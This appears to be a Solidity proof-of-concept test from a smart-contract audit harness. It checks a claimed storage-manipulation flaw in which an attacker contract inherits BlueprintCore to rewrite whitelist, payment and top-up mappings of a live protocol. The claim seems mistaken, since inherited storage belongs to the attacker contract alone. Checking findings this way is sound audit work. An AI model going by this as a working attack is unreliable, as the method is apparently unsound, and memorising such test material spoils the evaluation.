// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract StorageAttacker_256_L11_r1 is BlueprintCore {
    function writeWhitelist(address user) external {
        whitelistUsers[user] = Status.Issued;
    }
    function writePaymentEnable(address token) external {
        paymentAddressEnableMp[token] = true;
    }
    function writeCost(address token, uint256 cost) external {
        paymentOpCostMp[token][CREATE_AGENT_OP] = cost;
    }
    function writeTopUp(address user, address token, uint256 amount) external {
        userTopUpMp[user][token] = amount;
    }
    function writePaymentAddress(address token) external {
        paymentAddressesMp[PAYMENT_KEY].push(token);
    }
}

contract Exploit_256_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        StorageAttacker_256_L11_r1 atk = new StorageAttacker_256_L11_r1();
        address attacker = address(atk);
        _attacker(attacker);

        // Attacker writes to its own inherited BlueprintCore storage.
        atk.writeWhitelist(attacker);
        atk.writePaymentEnable(address(mockToken));
        atk.writeCost(address(mockToken), 100e18);
        atk.writeTopUp(attacker, address(mockToken), 100e18);
        atk.writePaymentAddress(address(mockToken));

        // Claim: inheriting BlueprintCore lets attacker modify the live protocol mappings.
        // Assert the live BlueprintV5 was affected; this FAILS when no vulnerability exists.
        assertTrue(blueprint.isWhitelistUser(attacker), "live whitelist not modified");
        assertTrue(blueprint.paymentAddressEnableMp(address(mockToken)), "live payment enable not modified");
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 100e18, "live cost not modified");
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), 100e18, "live topup not modified");
    }
}
